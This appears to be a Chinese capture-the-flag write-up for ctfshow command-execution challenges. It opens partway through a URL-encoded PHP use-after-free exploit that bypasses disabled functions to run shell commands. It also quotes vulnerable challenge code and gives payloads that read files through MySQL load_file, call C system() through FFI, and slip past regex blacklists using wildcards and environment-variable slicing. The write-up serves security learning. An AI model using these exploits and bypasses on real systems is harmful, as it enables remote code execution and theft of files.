3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%7d%20%65%6c%73%65%20%63%6f%6e%74%69%6e%75%65%3b%0a%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%6c%65%61%6b%20%3d%20%6c%65%61%6b%28%24%64%61%74%61%5f%61%64%64%72%2c%20%28%24%69%20%2b%20%34%29%20%2a%20%38%29%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%69%66%28%24%6c%65%61%6b%20%2d%20%24%62%61%73%65%20%3e%20%30%20%26%26%20%24%6c%65%61%6b%20%2d%20%24%62%61%73%65%20%3c%20%24%64%61%74%61%5f%61%64%64%72%20%2d%20%24%62%61%73%65%29%20%7b%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%24%64%65%72%65%66%20%3d%20%6c%65%61%6b%28%24%6c%65%61%6b%29%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%69%66%28%24%64%65%72%65%66%20%21%3d%20%30%78%37%38%36%35%36%38%33%32%36%65%36%39%36%32%29%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%63%6f%6e%74%69%6e%75%65%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%7d%20%65%6c%73%65%20%63%6f%6e%74%69%6e%75%65%3b%0a%0a%20%20%20%20%20%20%20%20%20%20%20%20%72%65%74%75%72%6e%20%24%64%61%74%61%5f%61%64%64%72%20%2b%20%24%69%20%2a%20%38%3b%0a%20%20%20%20%20%20%20%20%7d%0a%20%20%20%20%7d%0a%0a%20%20%20%20%66%75%6e%63%74%69%6f%6e%20%67%65%74%5f%62%69%6e%61%72%79%5f%62%61%73%65%28%24%62%69%6e%61%72%79%5f%6c%65%61%6b%29%20%7b%0a%20%20%20%20%20%20%20%20%24%62%61%73%65%20%3d%20%30%3b%0a%20%20%20%20%20%20%20%20%24%73%74%61%72%74%20%3d%20%24%62%69%6e%61%72%79%5f%6c%65%61%6b%20%26%20%30%78%66%66%66%66%66%66%66%66%66%66%66%66%66%30%30%30%3b%0a%20%20%20%20%20%20%20%20%66%6f%72%28%24%69%20%3d%20%30%3b%20%24%69%20%3c%20%30%78%31%30%30%30%3b%20%24%69%2b%2b%29%20%7b%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%61%64%64%72%20%3d%20%24%73%74%61%72%74%20%2d%20%30%78%31%30%30%30%20%2a%20%24%69%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%6c%65%61%6b%20%3d%20%6c%65%61%6b%28%24%61%64%64%72%2c%20%30%2c%20%37%29%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%69%66%28%24%6c%65%61%6b%20%3d%3d%20%30%78%31%30%31%30%32%34%36%34%63%34%35%37%66%29%20%7b%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%72%65%74%75%72%6e%20%24%61%64%64%72%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%7d%0a%20%20%20%20%20%20%20%20%7d%0a%20%20%20%20%7d%0a%0a%20%20%20%20%66%75%6e%63%74%69%6f%6e%20%67%65%74%5f%73%79%73%74%65%6d%28%24%62%61%73%69%63%5f%66%75%6e%63%73%29%20%7b%0a%20%20%20%20%20%20%20%20%24%61%64%64%72%20%3d%20%24%62%61%73%69%63%5f%66%75%6e%63%73%3b%0a%20%20%20%20%20%20%20%20%64%6f%20%7b%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%66%5f%65%6e%74%72%79%20%3d%20%6c%65%61%6b%28%24%61%64%64%72%29%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%66%5f%6e%61%6d%65%20%3d%20%6c%65%61%6b%28%24%66%5f%65%6e%74%72%79%2c%20%30%2c%20%36%29%3b%0a%0a%20%20%20%20%20%20%20%20%20%20%20%20%69%66%28%24%66%5f%6e%61%6d%65%20%3d%3d%20%30%78%36%64%36%35%37%34%37%33%37%39%37%33%29%20%7b%0a%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%72%65%74%75%72%6e%20%6c%65%61%6b%28%24%61%64%64%72%20%2b%20%38%29%3b%0a%20%20%20%20%20%20%20%20%20%20%20%20%7d%0a%20%20%20%20%20%20%20%20%20%20%20%20%24%61%64%64%72%20%2b%3d%20%30%78%32%30%3b%0a%20%20%20%20%20%20%20%20%7d%20%77%68%69%6c%65%28%24%66%5f%65%6e%74%72%79%20%21%3d%20%30%29%3b%0a%20%20%20%20%20%20%20%20%72%65%74%75%72%6e%20%66%61%6c%73%65%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%66%75%6e%63%74%69%6f%6e%20%74%72%69%67%67%65%72%5f%75%61%66%28%24%61%72%67%29%20%7b%0a%0a%20%20%20%20%20%20%20%20%24%61%72%67%20%3d%20%73%74%72%5f%73%68%75%66%66%6c%65%28%27%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%27%29%3b%0a%20%20%20%20%20%20%20%20%24%76%75%6c%6e%20%3d%20%6e%65%77%20%56%75%6c%6e%28%29%3b%0a%20%20%20%20%20%20%20%20%24%76%75%6c%6e%2d%3e%61%20%3d%20%24%61%72%67%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%69%66%28%73%74%72%69%73%74%72%28%50%48%50%5f%4f%53%2c%20%27%57%49%4e%27%29%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%27%54%68%69%73%20%50%6f%43%20%69%73%20%66%6f%72%20%2a%6e%69%78%20%73%79%73%74%65%6d%73%20%6f%6e%6c%79%2e%27%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%24%6e%5f%61%6c%6c%6f%63%20%3d%20%31%30%3b%20%0a%20%20%20%20%24%63%6f%6e%74%69%67%75%6f%75%73%20%3d%20%5b%5d%3b%0a%20%20%20%20%66%6f%72%28%24%69%20%3d%20%30%3b%20%24%69%20%3c%20%24%6e%5f%61%6c%6c%6f%63%3b%20%24%69%2b%2b%29%0a%20%20%20%20%20%20%20%20%24%63%6f%6e%74%69%67%75%6f%75%73%5b%5d%20%3d%20%73%74%72%5f%73%68%75%66%66%6c%65%28%27%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%41%27%29%3b%0a%0a%20%20%20%20%74%72%69%67%67%65%72%5f%75%61%66%28%27%78%27%29%3b%0a%20%20%20%20%24%61%62%63%20%3d%20%24%62%61%63%6b%74%72%61%63%65%5b%31%5d%5b%27%61%72%67%73%27%5d%5b%30%5d%3b%0a%0a%20%20%20%20%24%68%65%6c%70%65%72%20%3d%20%6e%65%77%20%48%65%6c%70%65%72%3b%0a%20%20%20%20%24%68%65%6c%70%65%72%2d%3e%62%20%3d%20%66%75%6e%63%74%69%6f%6e%20%28%24%78%29%20%7b%20%7d%3b%0a%0a%20%20%20%20%69%66%28%73%74%72%6c%65%6e%28%24%61%62%63%29%20%3d%3d%20%37%39%20%7c%7c%20%73%74%72%6c%65%6e%28%24%61%62%63%29%20%3d%3d%20%30%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%22%55%41%46%20%66%61%69%6c%65%64%22%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%24%63%6c%6f%73%75%72%65%5f%68%61%6e%64%6c%65%72%73%20%3d%20%73%74%72%32%70%74%72%28%24%61%62%63%2c%20%30%29%3b%0a%20%20%20%20%24%70%68%70%5f%68%65%61%70%20%3d%20%73%74%72%32%70%74%72%28%24%61%62%63%2c%20%30%78%35%38%29%3b%0a%20%20%20%20%24%61%62%63%5f%61%64%64%72%20%3d%20%24%70%68%70%5f%68%65%61%70%20%2d%20%30%78%63%38%3b%0a%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%36%30%2c%20%32%29%3b%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%37%30%2c%20%36%29%3b%0a%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%31%30%2c%20%24%61%62%63%5f%61%64%64%72%20%2b%20%30%78%36%30%29%3b%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%31%38%2c%20%30%78%61%29%3b%0a%0a%20%20%20%20%24%63%6c%6f%73%75%72%65%5f%6f%62%6a%20%3d%20%73%74%72%32%70%74%72%28%24%61%62%63%2c%20%30%78%32%30%29%3b%0a%0a%20%20%20%20%24%62%69%6e%61%72%79%5f%6c%65%61%6b%20%3d%20%6c%65%61%6b%28%24%63%6c%6f%73%75%72%65%5f%68%61%6e%64%6c%65%72%73%2c%20%38%29%3b%0a%20%20%20%20%69%66%28%21%28%24%62%61%73%65%20%3d%20%67%65%74%5f%62%69%6e%61%72%79%5f%62%61%73%65%28%24%62%69%6e%61%72%79%5f%6c%65%61%6b%29%29%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%22%43%6f%75%6c%64%6e%27%74%20%64%65%74%65%72%6d%69%6e%65%20%62%69%6e%61%72%79%20%62%61%73%65%20%61%64%64%72%65%73%73%22%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%69%66%28%21%28%24%65%6c%66%20%3d%20%70%61%72%73%65%5f%65%6c%66%28%24%62%61%73%65%29%29%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%22%43%6f%75%6c%64%6e%27%74%20%70%61%72%73%65%20%45%4c%46%20%68%65%61%64%65%72%22%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%69%66%28%21%28%24%62%61%73%69%63%5f%66%75%6e%63%73%20%3d%20%67%65%74%5f%62%61%73%69%63%5f%66%75%6e%63%73%28%24%62%61%73%65%2c%20%24%65%6c%66%29%29%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%22%43%6f%75%6c%64%6e%27%74%20%67%65%74%20%62%61%73%69%63%5f%66%75%6e%63%74%69%6f%6e%73%20%61%64%64%72%65%73%73%22%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%69%66%28%21%28%24%7a%69%66%5f%73%79%73%74%65%6d%20%3d%20%67%65%74%5f%73%79%73%74%65%6d%28%24%62%61%73%69%63%5f%66%75%6e%63%73%29%29%29%20%7b%0a%20%20%20%20%20%20%20%20%64%69%65%28%22%43%6f%75%6c%64%6e%27%74%20%67%65%74%20%7a%69%66%5f%73%79%73%74%65%6d%20%61%64%64%72%65%73%73%22%29%3b%0a%20%20%20%20%7d%0a%0a%0a%20%20%20%20%24%66%61%6b%65%5f%6f%62%6a%5f%6f%66%66%73%65%74%20%3d%20%30%78%64%30%3b%0a%20%20%20%20%66%6f%72%28%24%69%20%3d%20%30%3b%20%24%69%20%3c%20%30%78%31%31%30%3b%20%24%69%20%2b%3d%20%38%29%20%7b%0a%20%20%20%20%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%24%66%61%6b%65%5f%6f%62%6a%5f%6f%66%66%73%65%74%20%2b%20%24%69%2c%20%6c%65%61%6b%28%24%63%6c%6f%73%75%72%65%5f%6f%62%6a%2c%20%24%69%29%29%3b%0a%20%20%20%20%7d%0a%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%32%30%2c%20%24%61%62%63%5f%61%64%64%72%20%2b%20%24%66%61%6b%65%5f%6f%62%6a%5f%6f%66%66%73%65%74%29%3b%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%64%30%20%2b%20%30%78%33%38%2c%20%31%2c%20%34%29%3b%20%0a%20%20%20%20%77%72%69%74%65%28%24%61%62%63%2c%20%30%78%64%30%20%2b%20%30%78%36%38%2c%20%24%7a%69%66%5f%73%79%73%74%65%6d%29%3b%20%0a%0a%20%20%20%20%28%24%68%65%6c%70%65%72%2d%3e%62%29%28%24%63%6d%64%29%3b%0a%20%20%20%20%65%78%69%74%28%29%3b%0a%7d%0a%0a%63%74%66%73%68%6f%77%28%22%63%61%74%20%2f%66%6c%61%67%30%2e%74%78%74%22%29%3b%6f%62%5f%65%6e%64%5f%66%6c%75%73%68%28%29%3b%0a%3f%3e
```

![image-20240721195047056](https://oss.n0o0b.com/img/202407211950878.png)

ctfshow{b17c6689-2a10-4e6f-b03e-c2f49c222336}

> 当然还有另一种方法，下面的题会提到

## web73

> 命令执行，突破禁用函数，求你们别秀了

无源码

flag在/flagc.txt

![image-20240721210403688](https://oss.n0o0b.com/img/202407212104935.png)

这次没有访问限制了

```payload
c=include('/flagc.txt');die();
```

![image-20240721213804033](https://oss.n0o0b.com/img/202407212138327.png)

ctfshow{50d33b2a-5b97-4223-aac2-c78182441cb5}

## web74

> 命令执行，突破禁用函数，求你们别秀了

flagx.txt

![image-20240721214050771](https://oss.n0o0b.com/img/202407212140065.png)

```payload
c=include('/flagx.txt');die();
```

ctfshow{222aeadb-0ffb-42bc-8c80-74e8e0caae38}

## web75

> 命令执行，突破禁用函数，求你们别秀了

php有访问限制，UAF中strlen也被ban了，不过可以利用mysql绕过php访问限制

可以看到靶机是有mysql的

![image-20240721230236342](https://oss.n0o0b.com/img/202407212302460.png)

连接mysql，执行mysql语句`select load_file("/flag36.txt")`拿到flag

```payload
c=
$con = mysqli_connect("localhost","root","root");
$result = mysqli_query($con, 'select load_file("/flag36.txt")');
$row = mysqli_fetch_assoc($result);
foreach($row as $c)
	echo($c);
die();
```

![image-20240721230439141](https://oss.n0o0b.com/img/202407212304251.png)

ctfshow{fc5f2bcb-c2cc-43df-9513-0acd83f70f95}

## web76

> 命令执行，突破禁用函数，求你们别秀了

36d是吧，好好好

![image-20240721231207289](https://oss.n0o0b.com/img/202407212312415.png)

```payload
c=
$con = mysqli_connect("localhost","root","root");
$result = mysqli_query($con, 'select load_file("/flag36d.txt")');
$row = mysqli_fetch_assoc($result);
foreach($row as $a)
echo($a);
die();
```

ctfshow{d8877e6a-9560-453c-a216-9223feaf23db}

## web77

> 命令执行最后一题，php7.4，基本上命令执行就告一段落了

这题挺有意思，提示了php7.4的版本，在[PHP7.4: 新特性 - Manual](https://www.php.net/manual/zh/migration74.new-features.php#migration74.new-features.core.weakreference)中更新了FFI扩展

![image-20240721233003003](https://oss.n0o0b.com/img/202407212330096.png)

[PHP: 基础 FFI 用法 - Manual](https://www.php.net/manual/zh/ffi.examples-basic.php)，相当于我们可以api调用c语言的函数辣

![image-20240721232743588](https://oss.n0o0b.com/img/202407212327675.png)

> 本地搭建：[docker php7.4-apache FFI模块安装|n0o0b’s home](https://www.n0o0b.com/archives/a197f2d6-01d0-4f73-ab19-7bc7e1b1c728)

我们可以构造如下代码调用c的system来执行shell

```payload
c=
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("whoami");
```

可并无回显

外部函数接口在外部后台执行的，怎么会有回显呢

> 可以发现c执行的输出定向到linux标准输出，不走web
>
> 简单来说，php通过中间件输出到web，而外部调用c输出本地，个人理解，欢迎指正

![image-20240909193500734](https://oss.n0o0b.com/img/202409091935920.png)

再加两行

```payload
 $ffi->system("whoami > a");
 echo include"a"；
```

> a在当前目录下，没有限制

![image-20240722020912589](https://oss.n0o0b.com/img/202407220209704.png)

记住这个www-data，后面要考

```payload
c=
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("ls /> a");
include"a";
die();
```

![image-20240722013647556](https://oss.n0o0b.com/img/202407220136680.png)

```post
c=
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("cat flag36x.txt> a");
include"a.txt";
die();
```

竟然没有回显

![image-20240722020530256](https://oss.n0o0b.com/img/202407220205395.png)

46字节是有数据的，问题出在权限上，文件权限-r–r-----，而在前面提到用户是www-data，啥也干不了

![image-20240722020617598](https://oss.n0o0b.com/img/202407220206731.png)

问题不大，根目录下还有一个readflag，我们有读和执行的权限

![image-20240722023502047](https://oss.n0o0b.com/img/202407220235127.png)

是个ELF文件

![image-20240722023713345](https://oss.n0o0b.com/img/202407220237479.png)

down下来反编译一下

![image-20240722023736557](https://oss.n0o0b.com/img/202407220237641.png)

执行了`cat /flag36.txt`，按理和我们system执行的结果没区别，实则不然

![image-20240722031633775](https://oss.n0o0b.com/img/202407220316865.png)

此时我们再回到这个文件的权限上：`-r-sr-xr-x`，发现在`文件所有者`上的权限是`r-s`，而非`r-w`，这个`s`代表特殊权限（Setuid）。当 `s` 替代 `x` 时，表示设置了 setuid 位。这意味着当执行该文件时，它将以文件所有者的权限运行，而不是执行者的权限。

顿悟，直接执行该文件读出flag即可

```payload
c=
$ffi = FFI::cdef("int system(const char *command);");
$ffi->system("/readflag > a");
include"a";
die();
```

![image-20240722031727620](https://oss.n0o0b.com/img/202407220317728.png)

ctfshow{39dacd76-7b9a-4c28-a815-76d4bd5b5c9f}

> ctfshow flag getter和flag是倒过来输出的>

## web118

> flag in flag.php

有个post提交框，提交空白试试

![image-20240722170101863](https://oss.n0o0b.com/img/202407221701013.png)

报错发现提交的数据被传进system函数了，前端代码也有提示

接着测试发现小写字母、数字和大部分符号都被ban了，保留了`$`、`{`、`}`、`?`、`.`等

之前方法基本都用不了了，当然，有新姿势

先看一个好玩的

![image-20240722172644344](https://oss.n0o0b.com/img/202407221726454.png)

可以发现`${PATH:5:1}${PATH:11:1}`执行了`ls`

![image-20240722172750248](https://oss.n0o0b.com/img/202407221727335.png)

可以发现`${PATH:5:1}${PATH:11:1}`就是产出了`ls`，why?

这就要说到环境变量和linux中的切片了

- `set`可以查看所有本地环境变量，而这些环境变量基本全都是大写和字符组成

  ![image-20240722175410061](https://oss.n0o0b.com/img/202407221754226.png)
- 和php一样，echo $[变量名]可以打印出环境变量

  ![image-20240722175851253](https://oss.n0o0b.com/img/202407221758330.png)
- 在linux中`${var:offset:length}`为字符串切片，其中var为变量名，offset为开始的偏移量，length为截取长度

  > 当length为负数时，length为结束的偏移量

  ![image-20240722181328487](https://oss.n0o0b.com/img/202407221813575.png)

通过对环境变量的切片的方法，就可以利用环境变量中的字符构造出需要的命令

回到`${PATH:5:1}${PATH:11:1}`，利用`/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`中第6位(offset+1)字符`l`和第12位字符`s`，组合执行`ls`

那么问题来了，题目中数字被ban了，无法确定某个字符位置怎么办呢？

在[web57](#web57)中，有提到`$(())`相当于`0`，取反后就是`-1`，可是`(` `)`也被ban了

不过，`${}`会解析括号内所有的变量及运算式

![image-20240722210745362](https://oss.n0o0b.com/img/202407222107443.png)

如果，我们对一个空变量作取反运算呢

![image-20240722211012258](https://oss.n0o0b.com/img/202407222110359.png)

可以通过`${PATH:~N}`拿到了`PATH`环境变量的最后一个字符`n`，如果再拿到一个`l`，不就可以执行`nl`了吗
php web默认目录一般在`/var/www/html`，而`$PWD`存储工作目录，`${PWD:~N}`就可以拿到字符`l`

![image-20240722211906831](https://oss.n0o0b.com/img/202407222119913.png)

flag.php可以用`????????`表示

于是

```payload
${PATH:~N}${PWD:~N} ????????
```

![image-20240722212136691](https://oss.n0o0b.com/img/202407222121802.png)

ctfshow{a3aaa603-35f6-40be-89da-36fe7a049295}

当然，这题也可以利用`${#var}`对var变量的字符数量统计来任意位置字符提取，例如

![image-20240722212629163](https://oss.n0o0b.com/img/202407222126251.png)

## web119

这题多ban了`PATH`，无伤大雅

众所周知，linux指令是不可以用`?`通配的，但文件可以，指令也是通过调用bin文件夹下的文件执行的，而文件路径就可以用`?`通配了，搭配上一章的`${PWD:~N}`==>`n`是否可以构造出`nl`呢？

看一下`nl`指令在哪

![image-20240722224429631](https://oss.n0o0b.com/img/202407222244713.png)

```shell
/???/???/?${PWD:~N}
```

![image-20240722224604122](https://oss.n0o0b.com/img/202407222246209.png)

可以发现执行成功了，但问题来了，`/`被ban了，该怎么表示呢？

在环境变量`PWD`中，第一位就是`/`，可如何截取呢？

截取单个字符，`length=1`是尤为重要的

上一章结尾提到了，`${}`中变量前加`#`可以返回变量字符串长度，查看环境变量发现变量SHLVL值为1

![image-20240722175410061](https://oss.n0o0b.com/img/202407221754226.png)

变量`SHLVL`用来指示当前 shell 的嵌套层次，不能确定嵌套层次，但基本上是个位数

于是，构造

```payload
${PWD::${#SHLVL}}???${PWD::${#SHLVL}}???${PWD::${#SHLVL}}?${PWD:~N} ????????
```

![image-20240722225731539](https://oss.n0o0b.com/img/202407222257693.png)

## web120

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|PATH|BASH|HOME|\/|\(|\)|\[|\]|\\\\|\+|\-|\!|\=|\^|\*|\x26|\%|\<|\>|\'|\"|\`|\||\,/', $code)){
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>
```

又加了个长度限制，65个字符以内，问题不大

`$#` ==>传给脚本的参数个数

![image-20240722232446058](https://oss.n0o0b.com/img/202407222324146.png)

没想到`#`也是变量吧，其实`?`也是

将上一章`${PWD::${SHLVL}}`换成`${PWD::${##}}`即可

```payload
code=${PWD::${##}}???${PWD::${##}}???${PWD::${##}}?${PWD:~N} ????????
```

![image-20240722231422963](https://oss.n0o0b.com/img/202407222314065.png)

ctfshow{476342c1-1b4b-45c1-93ee-febebd6532b4}

## web121

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|FLAG|PATH|BASH|HOME|HISTIGNORE|HISTFILESIZE|HISTFILE|HISTCMD|USER|TERM|HOSTNAME|HOSTTYPE|MACHTYPE|PPID|SHLVL|FUNCNAME|\/|\(|\)|\[|\]|\\\\|\+|\-|_|~|\!|\=|\^|\*|\x26|\%|\<|\>|\'|\"|\`|\||\,/', $code)){
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>
```

喜欢玩极限是吧

利用`${PWD:${#IFS}:${##}}`截取`PWD`变量(`/var/www/html`)中第4个字符`r`，从而构造`/???/r??`执行 `/bin/rev`

> IFS=$’ \t\n’
>
> ![image-20240722235020157](https://oss.n0o0b.com/img/202407222350232.png)
>
> ![image-20240722235109166](https://oss.n0o0b.com/img/202407222351259.png)

![image-20240723000339716](https://oss.n0o0b.com/img/202407230003821.png)

```payload
${PWD::${##}}???${PWD::${##}}${PWD:${#IFS}:${##}}?? ????????
```

![image-20240723000404562](https://oss.n0o0b.com/img/202407230004658.png)

```payload
echo "galf"|rev
```

![image-20240723000654409](https://oss.n0o0b.com/img/202407230006506.png)

ctfshow{c46d1a47-a7b5-4a1f-80f5-f82079d02607}

## web122

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
if(isset($_POST['code'])){
    $code=$_POST['code'];
    if(!preg_match('/\x09|\x0a|[a-z]|[0-9]|FLAG|PATH|BASH|PWD|HISTIGNORE|HISTFILESIZE|HISTFILE|HISTCMD|USER|TERM|HOSTNAME|HOSTTYPE|MACHTYPE|PPID|SHLVL|FUNCNAME|\/|\(|\)|\[|\]|\\\\|\+|\-|_|~|\!|\=|\^|\*|\x26|#|%|\>|\'|\"|\`|\||\,/', $code)){
        if(strlen($code)>65){
            echo '<div align="center">'.'you are so long , I dont like '.'</div>';
        }
        else{
        echo '<div align="center">'.system($code).'</div>';
        }
    }
    else{
     echo '<div align="center">evil input</div>';
    }
}

?>
```

`PWD`和`#`也被ban了，蓟县，不过`<`被放出来了

先贴上payload

```payload
code=<A;${HOME::$?}???${HOME::$?}?????${RANDOM::$?} ????????
```

`<A;`构造异常指令，使得退出状态码为1，而`$?`值为最后命令的退出状态，0表示没有错误，其他表示有错误

> 常见的退出状态码

- **0**: 成功
- **1**: 一般错误，例如语法错误或未知命令
- **2**: Misuse of shell built-ins（内建命令使用错误），例如使用错误的选项
- **126**: 命令不可执行
- **127**: 命令未找到
- **128**: 无效的退出参数
- **128 + N**: 表示命令被信号 `N` 中断
- **130**: 命令通过 `Ctrl+C` 被用户终止

异常指令使`?`变量值为1，再利用`HOME`变量，构造`${HOME::$?}`，得到`/`

再利用`RANDOM`变量构造{RANDOM::?}随机输出第一位数字，当回赌狗，当首数字随机出4的时候，就可以执行`/???/?????4`了，即`/bin/base64`

![image-20240723004616502](https://oss.n0o0b.com/img/202407230046619.png)

当赌狗就完事了

![image-20240723005140874](https://oss.n0o0b.com/img/202407230051000.png)

```shell
echo "base64encode"|base64 -d
```

![image-20240723005403625](https://oss.n0o0b.com/img/202407230054715.png)

ctfshow{996be85e-39d9-4f0f-8ac5-ef492ffaff9d}

## web124

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: 收集自网络
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-10-06 14:04:45

*/

error_reporting(0);
//听说你很喜欢数学，不知道你是否爱它胜过爱flag
if(!isset($_GET['c'])){
    show_source(__FILE__);
}else{
    //例子 c=20-1
    $content = $_GET['c'];
    if (strlen($content) >= 80) {
        die("太长了不会算");
    }
    $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]'];
    foreach ($blacklist as $blackitem) {
        if (preg_match('/' . $blackitem . '/m', $content)) {
            die("请不要输入奇奇怪怪的字符");
        }
    }
    //常用数学函数http://www.w3school.com.cn/php/php_ref_math.asp
    $whitelist = ['abs', 'acos', 'acosh', 'asin', 'asinh', 'atan2', 'atan', 'atanh', 'base_convert', 'bindec', 'ceil', 'cos', 'cosh', 'decbin', 'dechex', 'decoct', 'deg2rad', 'exp', 'expm1', 'floor', 'fmod', 'getrandmax', 'hexdec', 'hypot', 'is_finite', 'is_infinite', 'is_nan', 'lcg_value', 'log10', 'log1p', 'log', 'max', 'min', 'mt_getrandmax', 'mt_rand', 'mt_srand', 'octdec', 'pi', 'pow', 'rad2deg', 'rand', 'round', 'sin', 'sinh', 'sqrt', 'srand', 'tan', 'tanh'];
    preg_match_all('/[a-zA-Z_\x7f-\xff][a-zA-Z_0-9\x7f-\xff]*/', $content, $used_funcs);
    foreach ($used_funcs[0] as $func) {
        if (!in_array($func, $whitelist)) {
            die("请不要输入奇奇怪怪的函数");
        }
    }
    //帮你算出答案
    eval('echo '.$content.';');
}
```

最后一题了

这题挺有意思，黑名单里的符号都不能出现，字母只能用白名单里的函数，数字随便用

函数全是数学函数

| 函数 | 描述 | PHP |
| --- | --- | --- |
| [abs()](https://www.w3school.com.cn/php/func_math_abs.asp) | 绝对值。 | 3 |
| [acos()](https://www.w3school.com.cn/php/func_math_acos.asp) | 反余弦。 | 3 |
| [acosh()](https://www.w3school.com.cn/php/func_math_acosh.asp) | 反双曲余弦。 | 4 |
| [asin()](https://www.w3school.com.cn/php/func_math_asin.asp) | 反正弦。 | 3 |
| [asinh()](https://www.w3school.com.cn/php/func_math_asinh.asp) | 反双曲正弦。 | 4 |
| [atan()](https://www.w3school.com.cn/php/func_math_atan.asp) | 反正切。 | 3 |
| [atan2()](https://www.w3school.com.cn/php/func_math_atan.asp) | 两个参数的反正切。 | 3 |
| [atanh()](https://www.w3school.com.cn/php/func_math_atanh.asp) | 反双曲正切。 | 4 |
| [base_convert()](https://www.w3school.com.cn/php/func_math_base_convert.asp) | 在任意进制之间转换数字。 | 3 |
| [bindec()](https://www.w3school.com.cn/php/func_math_bindec.asp) | 把二进制转换为十进制。 | 3 |
| [ceil()](https://www.w3school.com.cn/php/func_math_ceil.asp) | 向上舍入为最接近的整数。 | 3 |
| [cos()](https://www.w3school.com.cn/php/func_math_cos.asp) | 余弦。 | 3 |
| [cosh()](https://www.w3school.com.cn/php/func_math_cosh.asp) | 双曲余弦。 | 4 |
| [decbin()](https://www.w3school.com.cn/php/func_math_decbin.asp) | 把十进制转换为二进制。 | 3 |
| [dechex()](https://www.w3school.com.cn/php/func_math_dechex.asp) | 把十进制转换为十六进制。 | 3 |
| [decoct()](https://www.w3school.com.cn/php/func_math_decoct.asp) | 把十进制转换为八进制。 | 3 |
| [deg2rad()](https://www.w3school.com.cn/php/func_math_deg2rad.asp) | 将角度转换为弧度。 | 3 |
| [exp()](https://www.w3school.com.cn/php/func_math_exp.asp) | 返回 Ex 的值。 | 3 |
| [expm1()](https://www.w3school.com.cn/php/func_math_expm1.asp) | 返回 Ex - 1 的值。 | 4 |
| [floor()](https://www.w3school.com.cn/php/func_math_floor.asp) | 向下舍入为最接近的整数。 | 3 |
| [fmod()](https://www.w3school.com.cn/php/func_math_fmod.asp) | 返回除法的浮点数余数。 | 4 |
| [getrandmax()](https://www.w3school.com.cn/php/func_math_getrandmax.asp) | 显示随机数最大的可能值。 | 3 |
| [hexdec()](https://www.w3school.com.cn/php/func_math_hexdec.asp) | 把十六进制转换为十进制。 | 3 |
| [hypot()](https://www.w3school.com.cn/php/func_math_hypot.asp) | 计算直角三角形的斜边长度。 | 4 |
| [is_finite()](https://www.w3school.com.cn/php/func_math_is_finite.asp) | 判断是否为有限值。 | 4 |
| [is_infinite()](https://www.w3school.com.cn/php/func_math_is_infinite.asp) | 判断是否为无限值。 | 4 |
